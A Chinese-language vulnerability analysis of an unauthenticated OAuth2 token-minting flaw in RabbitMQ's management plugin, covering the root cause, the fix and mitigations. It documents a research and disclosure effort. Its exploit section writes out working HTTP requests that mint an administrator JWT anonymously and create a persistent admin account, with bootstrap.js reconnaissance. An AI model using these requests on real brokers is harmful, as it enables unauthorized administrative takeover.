# RabbitMQ Management OAuth2 Token 代理未授权令牌铸造 —— 漏洞原理分析

> **[English](VULN_ANALYSIS_EN.md)** ｜ 简体中文

**GHSA-cfvg-5q96-8mhm**（CVE 未分配）。本文全部技术结论以本仓实测证据为准；引用格式 `文件路径 | 关键行`。与本文对应的英文版为 `VULN_ANALYSIS_EN.md`（内容等价）。

## 1. 概述

| 项 | 值 |
|---|---|
| 漏洞名称 | RabbitMQ Management 插件 OAuth2 token 代理未授权令牌铸造（认证绕过） |
| Advisory | GHSA-cfvg-5q96-8mhm（repo advisory 全文落盘 `lanes/G1-B/repo_advisories.json`） |
| CVE | 未分配（截至 2026-12-02 检索为空） |
| 公开时间 | 2026-11-27T07:04:01Z |
| 严重程度 | Critical —— CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H（9.8），CWE-306（关键功能缺少认证） |
| 影响版本 | 4.4.0；4.3.3–4.3.7；4.2.9–4.2.12（前提：部署处于"受影响配置"形状，见 §2/§7） |
| 修复版本 | 4.4.1 / 4.3.8 / 4.2.13（PR #17937） |
| 攻击入口 | `POST /js/oidc-oauth/token-endpoint/<resource-server-id>`（管理端口，匿名可达） |
| 影响 | 无凭据远程攻击者借 broker 自己的 confidential client 身份从 IdP 铸出 JWT；该 JWT 在管理 API 上具有 administrator 权限，可持久化建号完全接管管理面 |

本仓交付：`delivery/poc.py`（stdlib 单文件 PoC，四步链）、`delivery/attack.pcap`（40 包完整攻击链）、`delivery/r6-response-excerpts.md`（修复前后五行对照原始响应）、本文。

## 2. 背景：文档化的 OAuth2 SSO 配置形状

management 插件官方支持把管理 UI 的登录交给外部 OAuth2/OIDC 提供方（Keycloak 等）。文档化配置形状（ini 键，值按部署填写）：

```ini
management.oauth_enabled = true
management.oauth_client_id  = <confidential client 的 id>
management.oauth_client_secret = <confidential client 的 secret>
management.oauth_provider_url = <IdP issuer>
management.oauth_resource_servers.1.id = rabbitmq
management.oauth_resource_servers.1.oauth_provider_url = <IdP issuer>
auth_backends.1 = rabbit_auth_backend_oauth2
```

本仓靶场实际配置：`lanes/G1-A/rabbitmq.conf | 行 14-21`。

**confidential client 形状是关键**：secret 只存放在 broker 侧，浏览器端永远拿不到。为此 management 插件内置一个 token 代理端点——UI 的登录流把换 token 的请求先发给 broker，由 broker 附加自己的 secret 再转发给 IdP。设计意图是"替已通过授权码流的用户完成 client 认证"。

advisory 明确：受影响配置就是上述文档化形状本身，不涉及运维误配（`lanes/G1-B/repo_advisories.json | "the affected setup is the documented one"`）。

## 3. 根因

### 3.1 端点注册无鉴权上下文

advisory 源码定位：`deps/rabbitmq_management/src/rabbit_mgmt_dispatcher.erl:52-55` —— token-endpoint 路由注册时没有挂鉴权上下文；整个 `rabbit_mgmt_oauth_token_proxy` 模块**不实现**管理资源普遍实现的 `is_authorized/3` 回调，因此匿名可达（`lanes/G1-B/repo_advisories.json | "Incriminated source code"` 节）。行为实证：无任何凭据的同请求拿到 `200`（§4 步骤 1，ROW1）。

### 3.2 匿名请求体读取与转发（v4.4.0 源码，本仓落盘副本 `lanes/G1-B/token_proxy_4.4.0.erl`）

- `handle_token/2`（行 88-101）：仅接受 POST（其他方法回 `405 Allow: POST`，行 99-100）；按路由绑定取 resource server id，`resolve/1` 成功即进入转发。
- `forward_token_request/5`（行 103-121）：从 IdP discovery 元数据解析出真实 token endpoint → `cowboy_req:read_urlencoded_body/1` 读取**匿名请求**的 form 体 → `inject_client_secret/2` → POST 给 IdP → 把 IdP 响应（含 `access_token` JSON）**原样回给匿名调用方**（`reply_json(Status, ...)` 连状态码一起透传，行 108-111）。全程没有任何 grant_type 过滤。

### 3.3 `inject_client_secret/2`：broker 替请求补 secret（行 125-131，注释在 123-124）

```erlang
inject_client_secret(Params, Secret) ->
    case lists:keymember(<<"client_secret">>, 1, Params) of
        true -> Params;
        false -> Params ++ [{<<"client_secret">>, Secret}]
    end.
```

调用方不带 `client_secret` 时，追加 broker 配置的 `management.oauth_client_secret`；其余 form 参数（**含 `scope`**）原样转发。注意 **`client_id` 不注入**：它由调用方显式给出（账本 F15，测试桩 `lanes/G1-B/token_proxy_http_SUITE_4.4.0.erl | 行 275-276 token_path/1`）。

**client_id 与 secret 的配对语义**（实测 F21）：broker 注入的是"它为自己配置的 client"所存的那个 secret，`client_id` 原样转发，两者在 IdP 侧做配对校验。所以 client_id 必须恰好是 broker 持有 secret 的那个 client——乱填 client_id 时 IdP 校验 client_id+secret 不配对，回 `401 {"error":"invalid_client","error_description":"Invalid client or Invalid client credentials"}`（IdP 错误体经代理转发）。"client_id 任意填就能打"是错误理解。

### 3.4 `resolve/1`：没有 secret 的部署打不动（行 149-176）

`resolve/1` 只为**配置了 secret** 的 resource server 服务：`build(_Id, undefined, _) -> {error, no_client_secret}`（行 175-176），代理回 404 拒服务。这解释了"照官方 OAuth2 教程原配不会中招"——教程 `conf/keycloak/rabbitmq.conf` 不配 `management.oauth_client_secret`（`lanes/G1-B/notes.md | tutorial 配置节`），不在受影响配置形状内；拿教程原配当靶子会得出假阴性。

### 3.5 OAuth2 client_credentials 滥用语义

`grant_type=client_credentials` 的本义是"client 以自己的身份、用自己的凭据换 token"。broker 是 confidential client，**它有凭据**——代理替匿名网络上的任意请求方完成了 client 认证。IdP 看到的是一次完全合法的 service account 铸币请求，于是给 broker 的 client 身份铸出 JWT，而 JWT 落到了攻击者手里。`password` grant 同理可触发（advisory；修复后两者同被拒）。

铸出 token 的 scope 由 IdP 侧 client 配置决定：Keycloak 把 client 的 defaultClientScopes 自动写进 scope claim（参考配置含 `rabbitmq.tag:administrator`，`lanes/G1-B/notes.md | test-realm.json 节`）。攻击者也可尝试用 `scope` 参数 relay 放大（advisory/Upwind 观点；本仓未单独实测——本靶场 admin scope 已由 defaultClientScopes 自动携带，见 §4 步骤 1）。

**跨监听面**（advisory 声称，本仓未实测，见 README 诚实边界）：`deps/rabbit_auth_backend_oauth2/src/rabbit_auth_backend_oauth2.erl:433-442` 从 SASL PLAIN 的 password 位读 token；audience 校验只解析 resource server、不绑定监听面，故同一 JWT 也被 AMQP 0-9-1 监听器接受。

### 3.6 侦察通道：真实环境参数从哪来

- **F20**：匿名 `GET /js/oidc-oauth/bootstrap.js` —— management UI 的 SSO 引导文件由服务端动态渲染，`set_oauth_settings({...})` 中明文给出 `oauth_client_id`、resource server id（即 token-endpoint 路径段）、`oauth_provider_url`、`oauth_scopes`、`use_token_endpoint_proxy`。**一条请求拿齐攻击所需全部参数**；`use_token_endpoint_proxy: true` 本身就是 confidential 代理形状（即受影响配置）的指纹（主会话对靶场 curl 实证，账本 F20）。
- **F22**：`GET /api/auth` 在 4.4.0 是 not_found（UAA 时代老端点），**不是** 4.4.0 的侦察通道。
- client_id 亦出现在 UI bootstrap/OIDC redirect 中（`lanes/G1-B/notes.md | 源码分析节`）。
- **该侦察已内置进交付 PoC**：`delivery/poc.py` 在 `--rs-id`/`--client-id` 缺省时先匿名 `GET /js/oidc-oauth/bootstrap.js`，解析 `set_oauth_settings({...})`（优先取 `use_token_endpoint_proxy:true` 的 resource server），解出 rs-id/client-id 直接使用；显式传参覆盖自动发现，发现失败回退默认值。

## 4. 利用链（本仓实测四步）

环境：rabbitmq:4.4.0-management + Keycloak 26（TLS），realm 内 client `my_spa_client`（confidential、serviceAccountsEnabled、aud mapper→rabbitmq、defaultClientScopes 含 `rabbitmq.tag:administrator`）。

### 步骤 1 —— 无凭据铸 token

```
POST /js/oidc-oauth/token-endpoint/rabbitmq HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=my_spa_client
```

无 Authorization 头、body 无 client_secret。响应 `200`（`delivery/r6-response-excerpts.md | ROW1: HTTP:200`）：

```json
{"access_token":"eyJ...<三段式JWT>...","expires_in":3600,"refresh_expires_in":0,
 "token_type":"Bearer","not-before-policy":0,"scope":"rabbitmq.tag:administrator"}
```

JWT payload 关键 claim（解码 ROW1 token）：`iss=https://g1a-keycloak:8443/realms/g1a`、`aud=rabbitmq`、`azp=my_spa_client`、`scope=rabbitmq.tag:administrator`；`jti` 每次铸币互异（可重复铸造）。

**scope 是怎么进来的**：攻击请求并没有带 scope。realm 里 `my_spa_client` 的 defaultClientScopes 含 `rabbitmq.tag:administrator`（clientScope protocolMappers=null，Keycloak 自动把已授予 scope 列进 JWT 的 scope claim），client_credentials 铸的 token 自动携带 defaultClientScopes——这是 client scope 机制的自然结果，不是 scope_aliases、不是 roles claim（账本 F14）。

### 步骤 2 —— token 在管理 API 上是 administrator

```
GET /api/whoami
Authorization: Bearer <步骤1 JWT>
```

响应 200：`{"name":"<sub>","tags":["administrator"],...}`（`lanes/G1-A/evidence/r5-clean-run.out | STEP2 行`）。broker 侧校验链：IdP JWKS 验签 → `aud=rabbitmq`（realm 的 aud mapper 写入）→ oauth2 后端按 scope 值映射 tag（`scope_prefix=rabbitmq.` 时 `rabbitmq.tag:administrator` → administrator 标签，账本 F14）。

### 步骤 3 —— 持久化建号

```
PUT /api/users/<marker-user>
Authorization: Bearer <步骤1 JWT>
Content-Type: application/json

{"password":"<随机>","tags":["administrator"]}
```

响应 201（已存在则 204）。管理面接管落地为持久账号。

### 步骤 4 —— 新账号密码登录

```
GET /api/whoami
Authorization: Basic <base64(marker-user:pw)>
```

响应 200、tags 含 administrator。密码凭据能登录依赖 `auth_backends.2=internal`：oauth2 后端在前，非 JWT 凭据落穿到 internal 后端（账本 F18）。

### 可重复性与判据

- R4 连打 3/3：3 次 200+JWT，jti 互异（`lanes/G2-A/evidence/r4-3of3.out | CP1_PASS`）。
- 现役环境重放 2/2：`lanes/G2-A/evidence/r7-poc-run1.out`、`r7-poc-run2-capture.out | POC_PASS EXIT:0`。
- PoC 脚本 `delivery/poc.py`：四步机器判据 `STEP 1..4 PASS/FAIL`，末行 `POC_PASS`/`POC_FAIL:<step>`，退出码 0/1。

## 5. 修复分析（PR #17937，4.4.1）

`forward_token_request/5` 读 body 后、转发前新增 `check_grant_type/1` 白名单（`lanes/G1-B/pr17937.diff | 行 111-118`）：

```erlang
check_grant_type(Params) ->
    case [Value || {<<"grant_type">>, Value} <- Params] of
        [<<"authorization_code">>] -> ok;
        [<<"refresh_token">>] -> ok;
        [Value] when is_binary(Value) -> {error, <<"unsupported_grant_type">>};
        _ -> {error, <<"invalid_request">>}
    end.
```

修复注释原文（`pr17937.diff | 行 108-110`）："This endpoint requires no authentication, so only grants that need a user login at the provider first are relayed. A repeated `grant_type` is refused because the provider may honour another occurrence."

- **端点保留**（UI 的 authorization_code 登录流仍需代理），只把 relay 范围收窄到需要"先有用户登录"的两种 grant。
- `grant_type` 多值/缺失/非二进制 → `400 invalid_request`（防参数重复注入，`pr17937.diff | 行 113-118` 的 `_` 分支）。
- 附带：body 解析抽到 `rabbit_mgmt_util:read_urlencoded_body/1`，捕获 cowboy 解析 exit（malformed body → 400），避免凭据进 crash log（`pr17937.diff | rabbit_mgmt_util.erl hunk`）。

修复版行为（本仓实测，同 conf/同 CA/同 IdP 的 4.4.1 对照容器）：

- 同攻击载荷 → `400 {"error":"unsupported_grant_type"}` —— **代理层自拒**，响应体无 `error_description`，与 IdP 转发错误体（含 `error_description`）形状可区分（`delivery/r6-response-excerpts.md | ROW5 vs ROW2`）。
- authorization_code（伪 code）转发仍活 → `400 {"error":"invalid_grant","error_description":"Code not valid"}`，错误来自 IdP 而非代理（`ROW5opt`）——**修复精准限 grant 而非拆端点**。
- 归因口径：伪造 code/refresh-token 的 relay 责任被维护方单独分诊为 provider 侧责任，`iss` 断言在 backlog，均不入本 advisory（`repo_advisories.json | "Fix status"` 节）。

## 6. 归因五行对照（原始响应逐字节见 `delivery/r6-response-excerpts.md`）

| # | 请求 | 版本 | 实测结果 | 归因 |
|---|---|---|---|---|
| 1 | `grant_type=client_credentials&client_id=my_spa_client` | 4.4.0 | `200` + 三段 JWT，scope=`rabbitmq.tag:administrator` | 漏洞成立：匿名铸币 |
| 2 | `grant_type=garbage&client_id=...` | 4.4.0 | `400 {"error":"unsupported_grant_type","error_description":"Unsupported grant_type"}` | 4.4.0 代理无 grant 过滤，IdP 错误体原样转发（拒的是 IdP 不是代理） |
| 3a | 空 body | 4.4.0 | `400 invalid_request "Missing form parameter: grant_type"` | 缺参被拒 |
| 3b | 只 grant_type、无 client_id | 4.4.0 | `401 invalid_client` | client_id/secret 不配对（与 F21 同形状） |
| 4 | `authorization_code` + 伪 code | 4.4.0 | `400 invalid_grant "Code not valid"`（带 error_description） | 正常 authorization_code 转发功能存活 |
| 5 | 同攻击载荷 | 4.4.1 | `400 {"error":"unsupported_grant_type"}`（无 error_description） | **修复判据核心：代理层自拒** |
| 附 | 行 4 载荷 | 4.4.1 | `400 invalid_grant`（带 error_description） | 白名单保留 authorization_code 转发，修复精准 |

机器判定：`lanes/G2-A/evidence/r6-verdict.txt | VERDICT=R6_PASS`。

## 7. 利用前置条件与缓解措施

### 前置条件（受影响配置四件，缺一不中）

1. `rabbitmq_management` + `rabbitmq_auth_backend_oauth2` 插件启用；
2. management 侧配置了 `oauth_provider_url` / `oauth_client_id` / **`oauth_client_secret`** —— secret 是洞的钥匙；没有 secret 时代理 `no_client_secret` 拒服务（§3.4）；
3. IdP 对 broker 可达，且该 client 允许 client_credentials（Keycloak：serviceAccountsEnabled=true）、其 defaultClientScopes/已授予 scope 含高权限 tag 映射（如 `rabbitmq.tag:administrator`）；
4. 管理端口对攻击者网络可达。

参数满足方式（真实环境侦察）：匿名 `GET /js/oidc-oauth/bootstrap.js` 一条请求拿齐 oauth_client_id / resource server id / oauth_provider_url / oauth_scopes（F20）；`/api/auth` 在 4.4.0 不可用（F22）。

### 缓解措施

1. 升级 4.4.1 / 4.3.8 / 4.2.13（PR #17937）。
2. 无法升级时：删除 `management.oauth_client_secret`（代理退化为拒服务；注意这会同时停用依赖代理的 UI SSO 登录流），或把管理端口置于前置认证/网络隔离之后。
3. 轮换该 confidential client 的 secret 并评估已铸 token：补丁不撤销补丁前已铸出的 JWT（媒体分析提醒，`lanes/G1-B/notes.md | 文章节`）。

## 8. 实测环境（本仓交付靶场形状）

| 组件 | 形状 |
|---|---|
| broker | `rabbitmq:4.4.0-management`，mgmt 18181→15672、amqp 18182→5672，自建 docker network |
| IdP | `quay.io/keycloak/keycloak:26.0`，TLS 18183→8443，`start-dev --import-realm`；realm 内 client `my_spa_client`（confidential + serviceAccountsEnabled，aud mapper→rabbitmq，defaultClientScopes 含 `rabbitmq.tag:administrator`） |
| 修复对照 | `rabbitmq:4.4.1-management`，18184→15672，同 conf/同 CA/同 IdP（仅换镜像 tag） |
| broker 配置 | `lanes/G1-A/rabbitmq.conf | 行 4-21`：oauth2 后端在 auth_backends.1、issuer https、management 侧四键、`auth_backends.2=internal` 供建号密码登录 |
| TLS | openssl 自签 CA，Keycloak 证书 SAN 含容器名；CA 挂载进 broker 信任 |

两个实测踩过的配置坑（照抄教程/想当然必踩）：

1. **management 侧 resource server 键没有 `oauth_provider_id`**：4.4.0 管理 OAuth2 只认旧键 `oauth_resource_servers.1.oauth_provider_url`；`oauth_provider_id` 是非法键，启动即拒——management 与 auth_oauth2 两节键名形状不同，不能互相照抄（账本 F16）。
2. **issuer 强制 https**：oauth2 认证后端拒 http issuer；Keycloak 未固定 hostname 时 issuer 按请求 Host 动态生成，discovery 校验必须从 broker 容器网内发起（账本 F17；issuer 在 conf 里按容器网形状写死，`lanes/G1-A/rabbitmq.conf | 行 7`）。

另有教程坑：官方 rabbitmq-oauth2-tutorial 原配不配 `management.oauth_client_secret` → 代理 `no_client_secret` 拒服务（404），那是配置不在受影响形状内，不是"漏洞打不动"（§3.4）。

部署值轮换与第二次活体验证（账本 F23）：主复现完成后，应操作者要求对部署值做了一次轮换——resource server id → `corp-rs-01`、OAuth2 client → `sso-web-777`、secret 换随机 24hex（conf 备份 `rabbitmq.conf.bak`）；旧值 `rabbitmq`/`my_spa_client` 已失效（IdP 回 `unauthorized_client`）。随后盲打验证：`python3 poc.py -t http://<TARGET>:18181`（不带任何其他参数），bootstrap.js 自动发现命中轮换后新值，全链 `POC_PASS`（JWT `jti=2cf70d6d…`，scope 仍 `rabbitmq.tag:administrator`）。这是第二次活体验证：证明攻击不依赖任何已知部署值，只依赖受影响配置形状本身。

UI 浏览器登录实测（账本 F24）：oauth 启用时管理 UI 默认隐藏账密表单（bootstrap.js 渲染 `"oauth_disable_basic_auth":true`）；显式配置 `management.oauth_disable_basic_auth = false` 并重启 broker 后，登录页出现 "Basic Authentication" 折叠面板（需点开展开）。靶场已按此配置并以自选账号浏览器实测：登录成功、进入 administrator 面板。附带边界：从容器网外用浏览器访问时点 SSO 按钮会报 "OAuth resource not available. OpenId Discovery endpoint https://g1a-keycloak:8443/... not reachable"——issuer 主机名仅容器网内可解析，账密登录不受影响。

环境保留状态：靶场（含 4.4.1 对照容器）按操作者指令保留现役、未销毁；R7 以现役环境完整重放 2/2 完成（见 README"诚实边界"）。

## 9. 参考

- GitHub repository advisory GHSA-cfvg-5q96-8mhm：<https://github.com/rabbitmq/rabbitmq/security/advisories/GHSA-cfvg-5q96-8mhm>（全文落盘 `lanes/G1-B/repo_advisories.json`）
- 修复 PR：rabbitmq/rabbitmq#17937（diff 落盘 `lanes/G1-B/pr17937.diff`）
- 官方 OAuth2 教程仓（realm/配置参考）：<https://github.com/rabbitmq/rabbitmq-oauth2-tutorial>（浅克隆落盘 `lanes/G1-B/tutorial-repo/`）
- Upwind 分析（UWV-2026-42655：root cause 定位与 AMQP 面结论）；The Hacker News 等媒体通报——均为通报级、无新配置细节，索引见 `lanes/G1-B/notes.md`
- 本仓证据索引：账本 `working-memory/rmq-oauth2-token-proxy.md`（LOCK F1–F22 + 判据）、交接卡 `working-memory/handoff-G1-A.md`、`working-memory/handoff-G2-A.md`
